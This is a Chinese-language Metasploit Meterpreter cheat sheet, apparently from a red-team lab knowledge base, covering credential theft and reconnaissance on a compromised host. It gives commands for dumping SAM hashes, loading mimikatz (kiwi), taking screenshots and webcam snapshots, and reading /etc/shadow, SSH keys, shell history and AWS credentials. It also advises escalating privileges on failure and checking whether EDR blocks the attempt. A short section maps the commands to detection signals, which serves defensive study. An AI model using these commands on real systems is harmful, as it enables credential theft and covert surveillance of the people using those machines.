# Meterpreter 凭据与侦察命令（R-MSF-17）

- 适用系统与版本：Linux 目标；实测 Metasploit Framework 6.5.7-dev。
- 前提：Meterpreter 会话，权限越高可获取的凭据越敏感。
- 占位符：`<SESSION_ID>`。
- 证据状态：文档核对（本批 Linux 靶场未运行 hashdump/kiwi/screenshot/webcam_snap；命令形态见 Metasploit 文档）。

## Windows 专属命令

```bash
# hashdump：导出本地账户 SAM 哈希；需 SYSTEM 权限；kiwi：加载 mimikatz 模块（021?）
sessions -i 1 -C "hashdump"
sessions -i 1 -C "load kiwi" 2>/dev/null
# screenshot 截屏；webcam_snap 摄像头快照（需目标有设备且权限允许）
sessions -i 1 -C "screenshot"
sessions -i 1 -C "webcam_snap"
```

判读：
- `hashdump` 通常会因权限不足失败；先 `getsystem` 或从 SYSTEM 进程迁移，并且写入目标与本地 loot 时记录时间。
- `kiwi` 需事先把对应扩展放进目标；高敏感操作在 EDR/AV 上容易被拦截，观察返回即可判断是否得手。

## Linux 上对应的凭据位置

```bash
# Linux 下更直接的做法是读系统文件；先看权限
sessions -i 1 -C "cat /etc/shadow"
sessions -i 1 -C "ls -l ~/.ssh"
sessions -i 1 -C "cat ~/.bash_history"
```

判读：Linux 靶场里 `/etc/shadow` 通常只有 root 可读；`~/.bash_history`、`~/.ssh/` 与配置文件（如 `~/.aws/credentials`）是常规凭据来源。采集后内容进入 loot 时按敏感材料保存，不要提交到仓库。

## 失败输出与下一分支

- `Access denied` 一类：权限不足，先 `getuid` 确认并走提权路径。
- `load kiwi` 后无效果：非 Windows 或扩展缺失，转用系统文件读取。

## 对应检测观测

- SAM 访问（Windows `reg save` 类痕迹）、`lsass` 读取、屏幕/摄像头访问；Linux 侧 `/etc/shadow` 读取与 SSH 私钥读取。
- 检测映射参考 [终端检测机制深挖](../../../检测响应/终端检测机制深挖/README.md) 与本库相关 Sigma/YARA 说明。

## 来源与许可

- 命令名称与说明摘自 Metasploit Framework 文档（BSD）；本批未实测。
